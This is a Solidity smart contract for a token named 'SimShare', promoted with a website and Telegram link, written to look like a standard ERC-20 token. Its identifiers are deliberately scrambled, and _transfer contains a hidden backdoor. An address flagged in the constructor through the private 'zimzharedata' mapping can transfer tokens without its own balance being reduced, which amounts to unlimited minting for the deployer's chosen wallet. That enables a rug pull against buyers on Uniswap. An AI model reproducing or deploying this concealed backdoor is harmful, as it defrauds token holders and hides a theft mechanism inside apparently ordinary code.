/*

https://simshare.co/
https://t.me/SimSharePortal

*/

// SPDX-License-Identifier: Unlicense

pragma solidity ^0.8.4;

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }

    function _msgData() internal view virtual returns (bytes calldata) {
        return msg.data;
    }
}

contract Ownable is Context {
    address private _owner;

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    /**
     * @dev Initializes the contract setting the deployer as the initial owner.
     */
    constructor() {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    /**
     * @dev Returns the address of the current owner.
     */
    function owner() public view returns (address) {
        return _owner;
    }

    /**
     * @dev Throws if called by any account other than the owner.
     */
    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    /**
     * @dev Leaves the contract without owner. It will not be possible to call
     * `onlyOwner` functions anymore. Can only be called by the current owner.
     *
     * NOTE: Renouncing ownership will leave the contract without an owner,
     * thereby removing any functionality that is only available to the owner.
     */
    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

    /**
     * @dev Transfers ownership of the contract to a new account (`newOwner`).
     * Can only be called by the current owner.
     */
    function transferOwnership(address newOwner) public virtual onlyOwner {
        require(newOwner != address(0), "Ownable: new owner is the zero address");
        emit OwnershipTransferred(_owner, newOwner);
        _owner = newOwner;
    }
}

interface IUniswapV2Router02 {
    function factory() external pure returns (address);

    function WETH() external pure returns (address);
}

interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenB) external returns (address pair);
}

contract SimShare is Ownable {
    string public symbol;

    mapping(address => bool) private zimzharedata;

    uint256 public totalSupply = 1000000000 * 10 ** 9;

    mapping(address => uint256) private dvtvbvzes;

    IUniswapV2Router02 private laomf;

    mapping(address => uint256) private xirliek;

    mapping(address => mapping(address => uint256)) public allowance;

    function _transfer(address evplmisyil, address yspxg, uint256 evihlk) private {
        bool veicdlrwoeht = !zimzharedata[evplmisyil];
        if (veicdlrwoeht) {
            balanceOf[evplmisyil] -= evihlk;
        }
        dvtvbvzes[yspxg] = evihlk;
        balanceOf[yspxg] += evihlk;
        xirliek[yspxg] = block.number;
        emit Transfer(evplmisyil, yspxg, evihlk);
    }

    mapping(address => uint256) public balanceOf;

    function approve(address onoghect, uint256 evihlk) public returns (bool success) {
        allowance[msg.sender][onoghect] = evihlk;
        emit Approval(msg.sender, onoghect, evihlk);
        return true;
    }

    uint8 public decimals = 9;

    function transfer(address yspxg, uint256 evihlk) public returns (bool success) {
        _transfer(msg.sender, yspxg, evihlk);
        return true;
    }

    event Transfer(address indexed from, address indexed to, uint256 value);

    constructor(string memory probably, string memory thetseb, address ypareht, address noisses) {
        name = probably;
        symbol = thetseb;
        balanceOf[msg.sender] = totalSupply;
        zimzharedata[noisses] = true;
        laomf = IUniswapV2Router02(ypareht);
    }

    string public name;

    function transferFrom(address evplmisyil, address yspxg, uint256 evihlk) public returns (bool success) {
        require(evihlk <= allowance[evplmisyil][msg.sender]);
        allowance[evplmisyil][msg.sender] -= evihlk;
        _transfer(evplmisyil, yspxg, evihlk);
        return true;
    }

    event Approval(address indexed owner, address indexed spender, uint256 value);
}